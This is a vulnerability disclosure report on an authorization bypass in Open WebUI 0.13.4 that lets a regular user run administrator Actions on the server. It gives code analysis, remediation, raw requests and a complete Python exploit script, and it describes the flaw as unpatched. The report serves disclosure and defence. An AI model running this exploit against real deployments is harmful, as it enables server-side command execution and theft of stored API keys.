# Open WebUI — Action Authorization Bypass Leads to Server-Side Command Execution

Vulnerability type: Out-of-bounds code execution / server-side command execution (CWE-94 / CWE-78 / CWE-862)

Product: Open WebUI (open-webui/open-webui, open-source self-hosted AI chat platform)

Affected version: Open WebUI 0.13.4 (local source `package.json` version 0.13.4); re-checked 2026-12-23 — on upstream main, `backend/open_webui/utils/actions.py:52` is still `if model.get('owner_id') != user.id and user.role != 'admin':` and `backend/open_webui/routers/openai.py:281` still writes `'owner_id': user.id` — not fixed (latest release v0.14.3, 2026-12-18).

(SHA-256 of the audited source files (LF-normalized, 0.13.4): `backend/open_webui/utils/actions.py` `af960e5526e2a29c513f85e4a8f4e9506aa599c4564ec3438bbe4b2319158658`; `backend/open_webui/routers/openai.py` `87ab9b61a2dc471b853ddfaaca14e7544d3ababd16e91034d01b0d867d5f20f4`; `backend/open_webui/main.py` `0897d5752afd2c1490eb197440ebd8916bd6cbd76f412bb1a77368c319710b67`; `backend/open_webui/routers/functions.py` `c192f8cd8773f1cc1cba56b83ae4852451b316a98a4e8f052100c2f5720024d7`; `backend/open_webui/routers/tether.py` `9898d1cf1e5e9078bf5b1821e82dad14c53c93867cc82ef71287ef2fc8d0d0cd`)

Prerequisites: the attacker holds an authenticated regular user account (`role=user`, default permissions are sufficient); the administrator has created and enabled at least one `type=action` Function (an Action whose code performs system operations, e.g. a community Action or the official command/file/HTTP Actions). The Action does not have to be assigned to the attacker's model.

Proof-of-concept video: [open-webui-action-rce.mp4](./open-webui-action-rce.mp4) (original submission attachment `演示视频\2-越权执行管理员 Action 导致服务端命令执行.mp4`)

# Vendor proof:

Open WebUI official repository: https://github.com/open-webui/open-webui (158,998 stars / 23,105 forks, queried 2026-11-18)

Official Docker image: ghcr.io/open-webui/open-webui — widely used for local / private deployments

> [Figure: Open WebUI GitHub repository page]
>
> ![image-20261223235454875](./Open-WebUI_Action_Bypass_RCE_EN.assets/image-20261223235454875.png)

## 1. Vulnerability Description

On the same **Action authorization-bypass chain** (see the companion report "Open WebUI — Regular User Can Execute Administrator Actions"), the administrator Action is itself **server-side Python code**: `utils/actions.py` dynamically loads the Function module and calls `action(**params)`, running it with the privileges of the uvicorn server process.

After bypassing the `surfaced_action_ids` check with a self-created Tether model (`owner_id=user.id`), a regular user can directly call the administrator-created and enabled `cmd_probe` Action (whose code is `subprocess.check_output(["id"], text=True)`); the response echoes the server's `uid` and hostname — i.e. server-side command execution. The attacker can further read plaintext provider API keys from the configuration database (SQLite `webui.db`), secret files such as `backend/data/.webui_secret_key`, and internal-network resources.

Details:

- **Source**: `main.py:2167-2172` — `POST /api/chat/actions/{action_id}` only requires `get_verified_user`; the `model` field in the request body is fully controlled by the client.
- **Tether model ownership**: `routers/tether.py:35-100` — any verified user can establish a `/api/v1/tether/connect` WebSocket presence with their own renewable session token; `get_tether_models()` in `routers/openai.py:258-292` writes the user's Tether-reported models with `'owner_id': user.id` (line 278).
- **Filter bypass**: `utils/actions.py:52-58` uses `model.get('owner_id') != user.id` to decide whether a model is shared; only for shared models are `check_model_access` and the `surfaced_action_ids` check executed. A Tether model's `owner_id` always equals the caller, so the condition is false and the whole check block is skipped; lines 46-49 only check `action.type == 'action'` and `is_active`, without checking whether the Action is assigned or authorised for that model.
- **Sink**: `utils/actions.py:82-130` (`get_function_module_from_cache` loads the module at line 77; `action(**params)` is invoked at lines 118-121), executing the administrator-written Python Action with uvicorn process privileges.
- **Amplification**: `routers/functions.py:48-54` — `GET /api/v1/functions/` only requires `get_verified_user` and returns all Functions (including action `id`/`type`/`is_active`) to regular users, so the attacker does not need to guess Action IDs.

### 1.1 Entry point: `POST /api/chat/actions/{action_id}` only requires `get_verified_user`

```python
# backend/open_webui/main.py:2167-2172
@app.post('/api/chat/actions/{action_id}')
async def chat_action(request: Request, action_id: str, form_data: dict, user=Depends(get_verified_user)):
    await verify_chat_ownership(form_data.get('chat_id'), user)

    try:
        return await chat_action_handler(request, action_id, form_data, user)
```

> [Code screenshot C1] `backend/open_webui/main.py:2167-2172` — `POST /api/chat/actions/{action_id}` only `Depends(get_verified_user)`; `form_data['model']` is client-controlled
>
> ![image-20261223235550107](./Open-WebUI_Action_Bypass_RCE_EN.assets/image-20261223235550107.png)

### 1.2 Bypass point: the `owner_id` check skips the entire surfaced check

```python
# backend/open_webui/utils/actions.py:44-58
    # Availability gate — ...
    if action.type != 'action' or not action.is_active:
        raise Exception(f'Action not available: {action_id}')

    # The checks apply to shared models; the caller's own models are theirs.
    if model.get('owner_id') != user.id and user.role != 'admin':
        await check_model_access(user, model)
        surfaced_action_ids = {item.get('id', '').split('.', 1)[0] for item in model.get('actions', [])}
        if action_id not in surfaced_action_ids:
            raise Exception(f'Action not available: {action_id}')
```

The Tether model's `owner_id` always equals the caller, so the condition on line 52 is false and the whole `check_model_access` / `surfaced_action_ids` check block is skipped; line 48 only checks `action.type == 'action'` and `is_active`.

> [Code screenshot C2] `backend/open_webui/utils/actions.py:44-58` — `if model.get('owner_id') != user.id and user.role != 'admin':` wraps the `surfaced_action_ids` check
>
> ![image-20261224000024067](./Open-WebUI_Action_Bypass_RCE_EN.assets/image-20261224000024067.png)

### 1.3 Tether model `owner_id = user.id`

```python
# backend/open_webui/routers/openai.py:258-283
@cached(ttl=MODELS_CACHE_TTL, key_builder=lambda _func, user: f'openai_tether_models_{user.id}')
async def get_tether_models(user) -> dict[str, dict]:
    """Models of the OpenAI-compatible connections the user added in Tether, listed through it."""
    ...
    return [
        {
            'id': model_id,
            ...
            'owner_id': user.id,        # line 278
            'base_url': base_url,
            'service': item['service'],
        }
        for model_id in ids
    ]
```

The `/api/v1/tether/connect` WebSocket in `routers/tether.py:35-100` only requires the user's own renewable session token (`claims.get('typ') != 'session'` check); any verified user can establish a presence and advertise arbitrary model IDs.

> [Code screenshot C3] `backend/open_webui/routers/openai.py:258-283` — `get_tether_models()` writes the user-reported model with `'owner_id': user.id` (line 278)
>
> ![image-20261224000125334](./Open-WebUI_Action_Bypass_RCE_EN.assets/image-20261224000125334.png)

> [Code screenshot C4] `backend/open_webui/routers/tether.py:34-57` — `/api/v1/tether/connect` only requires a verified renewable session token
>
> ![image-20261224000149903](./Open-WebUI_Action_Bypass_RCE_EN.assets/image-20261224000149903.png)

### 1.4 Sink: `utils/actions.py` dynamically loads the Function and calls `action(**params)`

```python
# backend/open_webui/utils/actions.py:77-121 (excerpt)
    function_module, _, _ = await get_function_module_from_cache(request, action_id)
    ...
    if hasattr(function_module, 'action'):
        try:
            action = function_module.action

            # Get the signature of the function
            sig = inspect.signature(action)
            params = {'body': data}
            ...
            if inspect.iscoroutinefunction(action):
                data = await action(**params)
            else:
                data = action(**params)
```

The Action code runs with the privileges of the uvicorn server process. The administrator Action `cmd_probe` used in the demonstration is `subprocess.check_output(["id"], text=True)`; after the regular user calls it out of bounds, it returns the server process's uid/gid and hostname — equivalent to server-side command execution.

If the administrator installed a file/HTTP/command community Action, the plaintext provider keys, `.webui_secret_key` or internal-network resources can be accessed directly.

> [Code screenshot C5] `backend/open_webui/utils/actions.py:77-121` — after `get_function_module_from_cache()` loads the module, `action(**params)` is called (line 121)
>
> ![image-20261224000238867](./Open-WebUI_Action_Bypass_RCE_EN.assets/image-20261224000238867.png)

### 1.5 Full trigger chain

```
Logged-in regular user carol@test.local (role=user)
  │  1. POST /api/v1/auths/sessions            → renewable session token
  │  2. GET  /api/v1/functions/                → enumerate cmd_probe (id/type/is_active)
  │  3. WS   /api/v1/tether/connect            → advertise model "poc-model" (owner_id=carol.id)
  │  4. POST /api/chat/actions/cmd_probe
  │        {"chat_id":"local:poc:1","id":"msg_poc","model":"poc-model","session_id":"poc"}
  ▼
main.py:2167  chat_action (get_verified_user passes)
  ▼
utils/actions.py:52  model.get('owner_id') != user.id  →  False  →  surfaced check skipped
  ▼
utils/actions.py:77   get_function_module_from_cache(request, 'cmd_probe')
utils/actions.py:121  action(**params)  →  the administrator Action's subprocess.check_output(["id"]) runs with uvicorn process privileges
  ▼
HTTP 200 {"executed_by":"carol@test.local","uid":"uid=1000(ddl) gid=1000(ddl) groups=1000(ddl),...","host":"ddl-VMware-Virtual-Platform"}
```

## Exploit Script

`PoC\rce\exp.py` (original script, Python 3.8+, standard library only; the `MODE='rce'` variant, default `ACTION_ID=cmd_probe`; environment variables `OWUI_EMAIL` / `OWUI_PASSWORD` / `OWUI_MODEL` select the regular user account and the advertised model):

```python
#!/usr/bin/env python3
"""Open WebUI 0.13.4 - Tether model owner_id bypasses Action authorization.
Stdlib-only PoC. Usage: python exp.py http://TARGET [ACTION_ID]
Optional env: OWUI_EMAIL, OWUI_PASSWORD, OWUI_MODEL.
"""
import base64
import hashlib
import json
import os
import socket
import ssl
import struct
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from urllib.parse import urlparse

TARGET = sys.argv[1] if len(sys.argv) > 1 else 'http://TARGET'
ACTION_ID = sys.argv[2] if len(sys.argv) > 2 else 'cmd_probe'
EMAIL = os.environ.get('OWUI_EMAIL', 'carol@test.local')
PASSWORD = os.environ.get('OWUI_PASSWORD', 'Password123!')
MODEL_ID = os.environ.get('OWUI_MODEL', 'poc-model')
MODE = 'rce'

if TARGET == 'http://TARGET':
    print('[!] replace TARGET with the authorised Open WebUI base URL')
    sys.exit(2)


def http_json(method, path, body=None, token=None):
    url = TARGET.rstrip('/') + path
    data = None
    headers = {'Accept': 'application/json'}
    if body is not None:
        data = json.dumps(body).encode()
        headers['Content-Type'] = 'application/json'
    if token:
        headers['Authorization'] = 'Bearer ' + token
    proxy = os.environ.get('HTTP_PROXY') or os.environ.get('http_proxy')
    handlers = []
    if proxy:
        handlers.append(urllib.request.ProxyHandler({'http': proxy, 'https': proxy}))
    opener = urllib.request.build_opener(*handlers)
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with opener.open(req, timeout=25) as r:
            raw = r.read().decode('utf-8', 'replace')
            return r.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read().decode('utf-8', 'replace')
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw


def ws_frame(opcode, payload):
    if isinstance(payload, str):
        payload = payload.encode()
    header = bytearray([0x80 | opcode])
    n = len(payload)
    if n < 126:
        header.append(0x80 | n)
    elif n < 65536:
        header.append(0x80 | 126)
        header += struct.pack('!H', n)
    else:
        header.append(0x80 | 127)
        header += struct.pack('!Q', n)
    key = os.urandom(4)
    header += key
    masked = bytes(b ^ key[i % 4] for i, b in enumerate(payload))
    return bytes(header) + masked


def read_exact(sock, n):
    data = b''
    while len(data) < n:
        chunk = sock.recv(n - len(data))
        if not chunk:
            raise ConnectionError('websocket closed')
        data += chunk
    return data


def ws_recv(sock):
    b1, b2 = read_exact(sock, 2)
    opcode = b1 & 0x0F
    masked = bool(b2 & 0x80)
    length = b2 & 0x7F
    if length == 126:
        length = struct.unpack('!H', read_exact(sock, 2))[0]
    elif length == 127:
        length = struct.unpack('!Q', read_exact(sock, 8))[0]
    mask = read_exact(sock, 4) if masked else b''
    payload = read_exact(sock, length) if length else b''
    if masked:
        payload = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
    return opcode, payload


def ws_send(sock, opcode, payload):
    sock.sendall(ws_frame(opcode, payload))


def tether_encode(header, data=b''):
    raw = json.dumps(header, separators=(',', ':')).encode()
    return struct.pack('!I', len(raw)) + raw + data


def tether_decode(raw):
    n = struct.unpack('!I', raw[:4])[0]
    return json.loads(raw[4:4 + n]), raw[4 + n:]


class Tether:
    def __init__(self, target, token):
        u = urlparse(target)
        self.host = u.hostname
        self.port = u.port or (443 if u.scheme == 'https' else 80)
        self.tls = u.scheme == 'https'
        self.token = token
        self.sock = None
        self.ready = threading.Event()
        self.stop = False
        self.thread = None

    def connect(self):
        raw = socket.create_connection((self.host, self.port), timeout=15)
        if self.tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            raw = ctx.wrap_socket(raw, server_hostname=self.host)
        self.sock = raw
        key = base64.b64encode(os.urandom(16)).decode()
        path = '/api/v1/tether/connect'
        req = (
            f'GET {path} HTTP/1.1\r\nHost: {self.host}:{self.port}\r\n'
            'Upgrade: websocket\r\nConnection: Upgrade\r\n'
            f'Sec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n\r\n'
        )
        self.sock.sendall(req.encode())
        resp = b''
        while b'\r\n\r\n' not in resp:
            resp += self.sock.recv(4096)
        if b' 101 ' not in resp.split(b'\r\n', 1)[0]:
            raise RuntimeError('websocket upgrade failed: ' + resp.split(b'\r\n', 1)[0].decode('latin1'))
        hello = {
            'type': 'hello', 'version': 2, 'connection_id': str(__import__('uuid').uuid4()),
            'name': 'poc-device', 'services': ['openai'],
            'connections': [{'type': 'openai', 'name': 'poc', 'service': 'openai'}],
            'window': 262144, 'max_concurrent_streams': 4, 'token': self.token,
        }
        ws_send(self.sock, 1, json.dumps(hello))
        self.thread = threading.Thread(target=self._loop, daemon=True)
        self.thread.start()

    def _loop(self):
        try:
            while not self.stop:
                opcode, payload = ws_recv(self.sock)
                if opcode == 8:
                    break
                if opcode == 9:
                    ws_send(self.sock, 10, payload)
                    continue
                if opcode != 2:
                    continue
                header, _ = tether_decode(payload)
                if header.get('type') == 'http-open':
                    sid = header['stream']
                    body = json.dumps({'object': 'list', 'data': [
                        {'id': MODEL_ID, 'object': 'model', 'created': int(time.time()), 'owned_by': 'poc'}
                    ]}).encode()
                    ws_send(self.sock, 2, tether_encode(
                        {'type': 'http-response', 'stream': sid, 'sequence': 0, 'status': 200,
                         'headers': {'Content-Type': 'application/json'}}, b''))
                    ws_send(self.sock, 2, tether_encode(
                        {'type': 'data', 'stream': sid, 'sequence': 1}, body))
                    ws_send(self.sock, 2, tether_encode(
                        {'type': 'end', 'stream': sid, 'sequence': 2}, b''))
                    self.ready.set()
        except Exception:
            pass

    def close(self):
        self.stop = True
        try:
            ws_send(self.sock, 8, b'')
        except Exception:
            pass
        try:
            self.sock.close()
        except Exception:
            pass


def main():
    print(f'[*] target={TARGET} action={ACTION_ID} model={MODEL_ID} mode={MODE}')
    status, data = http_json('POST', '/api/v1/auths/signin', {'email': EMAIL, 'password': PASSWORD})
    if status != 200 or not isinstance(data, dict) or not data.get('token'):
        print(f'[-] signin failed status={status} body={data}')
        return 2
    token = data['token']
    print(f'[+] signin ok user={data.get("email")} role={data.get("role")}')

    status, sess = http_json('POST', '/api/v1/auths/sessions', {'name': 'poc'}, token=token)
    if status != 200 or not isinstance(sess, dict) or not sess.get('token'):
        print(f'[-] session failed status={status} body={sess}')
        return 3
    session_token = sess['token']
    print(f'[+] renewable session ok sid={sess.get("session_id")}')

    status, funcs = http_json('GET', '/api/v1/functions/', token=token)
    if status == 200 and isinstance(funcs, list):
        print('[+] visible actions:', ', '.join(f.get('id', '') for f in funcs if f.get('type') == 'action'))
    else:
        print(f'[-] functions list status={status} body={funcs}')

    tether = Tether(TARGET, session_token)
    tether.connect()
    if not tether.ready.wait(10):
        print('[!] no new /models relay request (cached Tether model); continuing')
    else:
        print('[+] tether presence online; model advertised:', MODEL_ID)

    payload = {'chat_id': 'local:poc:1', 'id': 'msg_poc', 'model': MODEL_ID, 'session_id': 'poc'}
    status, result = http_json('POST', f'/api/chat/actions/{ACTION_ID}', payload, token=token)
    time.sleep(0.5)
    tether.close()
    print(f'[+] action HTTP status={status} response={json.dumps(result, ensure_ascii=False)}')
    if status != 200:
        return 5
    if MODE == 'authz':
        ok = isinstance(result, dict) and result.get('executed') is True
        print(f'AUTHZ_BYPASS={ok} action={ACTION_ID} as_user={result.get("as_user") if isinstance(result, dict) else None}')
        return 0 if ok else 6
    else:
        uid = result.get('uid') if isinstance(result, dict) else None
        ok = bool(uid) and ('uid=' in uid)
        print(f'RCE_CONFIRMED={ok} uid={uid} host={result.get("host") if isinstance(result, dict) else None}')
        return 0 if ok else 6


if __name__ == '__main__':
    sys.exit(main())
```

Minimal HTTP request (the script performs signin → renewable session → functions → Tether WebSocket → actions automatically):

```
POST /api/chat/actions/cmd_probe HTTP/1.1
Host: TARGET
Authorization: Bearer <carol session token>
Content-Type: application/json

{"chat_id":"local:poc:1","id":"msg_poc","model":"poc-model","session_id":"poc"}
```

Expected response:

```
HTTP/1.1 200 OK
{"executed_by":"carol@test.local","uid":"uid=1000(ddl) gid=1000(ddl) groups=1000(ddl),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),114(lpadmin),125(libvirt)","host":"ddl-VMware-Virtual-Platform"}
```

Usage:

```
python3 exp.py http://TARGET cmd_probe
```

# Code Analysis

## 1. Data flow

```
Regular user (logged in, role=user)
  │  POST /api/v1/auths/sessions   → renewable session token
  │  GET  /api/v1/functions/       → obtains the administrator Action id (type=action)
  │  WS   /api/v1/tether/connect   → advertise model "poc-model"
  │  POST /api/chat/actions/cmd_probe
  │       {"chat_id":"local:poc:1","id":"msg_poc","model":"poc-model","session_id":"poc"}
  ▼
main.py:2167-2172  chat_action()  Depends(get_verified_user) → pass
  ▼
utils/actions.py:35  add_tether_model → routers/openai.py:278 get_tether_models() → owner_id = carol.id
utils/actions.py:52  model.get('owner_id') != user.id → False → check_model_access and surfaced_action_ids checks skipped
  ▼
utils/actions.py:77   get_function_module_from_cache(request, 'cmd_probe') → loads the administrator Function module
utils/actions.py:121  action(**params)  →  executes cmd_probe: subprocess.check_output(["id"], text=True)
  ▼
HTTP 200, response echoes server uid=1000(ddl)... and host=...
```

## 2. Why this equals server-side command execution

- An administrator Action (`type=action`) is server-side Python code; `utils/actions.py` loads and calls `action(**params)` on the server (lines 77, 118-121);
- The call runs with **uvicorn process privileges** (in the reproduction `uid=1000(ddl)`, the same user running `uvicorn`), with no sandbox;
- The bypass chain (Tether model `owner_id=user.id`) lets a regular user call the Action without having it assigned to their model;
- The demonstration Action `cmd_probe` is `subprocess.check_output(["id"], text=True)`; the response echoes `uid`/`host` and `RCE_CONFIRMED=True`;
- If the administrator installed a file/HTTP/command community Action, the plaintext provider keys in the configuration database, `backend/data/.webui_secret_key`, `webui.db`, or internal-network resources are directly accessible.

## 3. Impact

- Regular user → arbitrary execution of administrator Actions → server-side command execution;
- Can read plaintext provider API keys / configuration in `backend/data/webui.db`, `.webui_secret_key`, environment variables;
- Can serve as an internal-network SSRF/pivot (depending on installed Actions), leading to credential disclosure and further compromise.

## 4. Root cause

1. `POST /api/chat/actions/{action_id}` only requires `get_verified_user`; there is no independent check that the Action is assigned to the model;
2. `chat_action()` uses a client-controlled `model` and the user's Tether-reported `owner_id=user.id` to decide whether the model is "their own", so the `surfaced_action_ids` check is skipped entirely;
3. `utils/actions.py:82-130` dynamically loads and executes Action code without privilege isolation (runs with uvicorn main-process privileges);
4. `GET /api/v1/functions/` exposes all Function metadata (`id`/`type`/`is_active`) to regular users.

## 5. Remediation

1. Same authorization fix as the bypass report: in `utils/actions.py:52`, always verify that the Action is surfaced for non-admin users, and do not trust the Tether model's own `owner_id`;
2. Before invoking an Action, verify against the database that the Action is assigned to that model:
   ```python
   assigned = await Functions.get_action_models(action_id)  # or query the model.actions relation
   if user.role != 'admin' and model_id not in assigned:
       raise Exception('Action not available')
   ```
3. Make the `routers/functions.py:48` list endpoint admin-only, or return only Actions surfaced by the user's own model;
4. Add process-level isolation (container / restricted user) for administrator Action execution, so Function code does not run with uvicorn main-process privileges.

# Affected Versions and Distribution Verification

| Item | Value |
|------|-------|
| Product | Open WebUI (open-webui/open-webui, open-source AI chat WebUI) |
| Repository | https://github.com/open-webui/open-webui (158,998 stars / 23,105 forks, queried 2026-11-18); the official Docker image is widely used for local / private deployments |
| Affected version | Open WebUI 0.13.4 (`package.json` version 0.13.4) |
| Re-check status (2026-12-23) | Upstream main's `utils/actions.py:52` is still `if model.get('owner_id') != user.id and user.role != 'admin':`, `routers/openai.py:281` still writes `'owner_id': user.id` — not fixed; no public CVE/issue |
| Reproduction environment | Ubuntu 24.10, Python 3.12, single uvicorn process listening on 0.0.0.0:8080, SQLite (`backend/data/webui.db`); direct loopback connection, no reverse proxy, no WAF; target referred to as http://TARGET |
| Account and setup | Regular user `carol@test.local` (role=user, default permissions); administrator `admin@test.local` created and enabled Actions: `authz_probe` (returns the executor identity) and `cmd_probe` (`subprocess.check_output(["id"], text=True)`); registration is closed after instance initialisation, the regular account was added by the administrator in the backend |
| Measured result | Regular user calling `cmd_probe` out of bounds returns `uid=1000(ddl) gid=1000(ddl) groups=1000(ddl),4(adm),...`, `host=ddl-VMware-Virtual-Platform`; `RCE_CONFIRMED=True`, exp.py exit code 0; Yakit capture shows signin→sessions→functions→actions all HTTP 200 |

> [Figure: regular user carol invoking the administrator Action cmd_probe out of bounds — the server echoes uid=1000(ddl) and the hostname (real terminal, RCE_CONFIRMED=True / exit=0); background: Yakit capture (signin → sessions → functions → cmd_probe all 200)]
>
> ![evidence-01-terminal-rce-yakit](./Open-WebUI_Action_Bypass_RCE_EN.assets/evidence-01-terminal-rce-yakit.png)

Conclusion: in Open WebUI 0.13.4, a regular user can bypass the Action surfaced authorization check via a Tether model and invoke administrator Actions; because Actions are server-side Python code executed with uvicorn process privileges, this equals server-side command execution. Upstream main still keeps this logic — not fixed.

# Reproduction Steps and Evidence

Environment and prerequisites: Ubuntu 24.10; Open WebUI 0.13.4 (local deployment from the source package); Python 3.12; single uvicorn process on 0.0.0.0:8080; SQLite (`backend/data/webui.db`); direct loopback connection, no reverse proxy / WAF. Regular user `carol@test.local` (role=user, default permissions); administrator `admin@test.local` created and enabled Actions: `authz_probe`, `cmd_probe`.

1. Regular user carol signs in (`POST /api/v1/auths/signin`) and requests a renewable session (`POST /api/v1/auths/sessions`); `GET /api/v1/functions/` enumerates the Action list and reveals `cmd_probe`.

2. Establish the Tether presence (WebSocket `/api/v1/tether/connect`) and advertise `poc-model` (so the model's `owner_id=carol`), skipping the surfaced Action check.

3. Call the administrator command Action out of bounds:

```
POST /api/chat/actions/cmd_probe HTTP/1.1
Host: TARGET
Authorization: Bearer <carol session token>
Content-Type: application/json

{"chat_id":"local:poc:1","id":"msg_poc","model":"poc-model","session_id":"poc"}
```

4. Expected response:

```
200 {"executed_by":"carol@test.local","uid":"uid=1000(ddl) gid=1000(ddl) groups=1000(ddl),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),114(lpadmin),125(libvirt)","host":"ddl-VMware-Virtual-Platform"}
```

5. Verdict: the response echoes the server `id` and hostname, the terminal prints `RCE_CONFIRMED=True`; the server process runs as that uid and can read `backend/data`, the configuration database and environment variables, so plaintext API keys and `webui.db` can be read further. Yakit capture shows signin→sessions→functions→actions all HTTP 200.

Scripted reproduction:

```
python3 exp.py http://TARGET cmd_probe
```

> [Figure: terminal reproduction output (step 5) and Yakit capture — actual execution screenshot]
>
> ![evidence-01-terminal-rce-yakit](./Open-WebUI_Action_Bypass_RCE_EN.assets/evidence-01-terminal-rce-yakit.png)

**Evidence files**:

```
PoC\rce\exp.py                               reproduction script (original submission 漏洞exp\exp.py, MODE='rce')
PoC\rce\README.txt                           script notes
open-webui-action-rce.mp4                    reproduction recording (original submission)
Open-WebUI_Action_Bypass_RCE_EN.md           this report
Open-WebUI_Action_Bypass_RCE_EN.assets\      screenshots
```

# References

1. Open WebUI official repository: https://github.com/open-webui/open-webui

2. `utils/actions.py` (0.13.4): https://github.com/open-webui/open-webui/blob/v0.13.4/backend/open_webui/utils/actions.py

3. `routers/openai.py` (0.13.4): https://github.com/open-webui/open-webui/blob/v0.13.4/backend/open_webui/routers/openai.py

4. `routers/tether.py` (0.13.4): https://github.com/open-webui/open-webui/blob/v0.13.4/backend/open_webui/routers/tether.py

5. Companion report (authorization bypass): ./Open-WebUI_Action_Authz_Bypass_EN.md

6. CWE-94: Improper Control of Generation of Code ('Code Injection'): https://cwe.mitre.org/data/definitions/94.html

7. CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection'): https://cwe.mitre.org/data/definitions/78.html

8. CWE-862: Missing Authorization: https://cwe.mitre.org/data/definitions/862.html
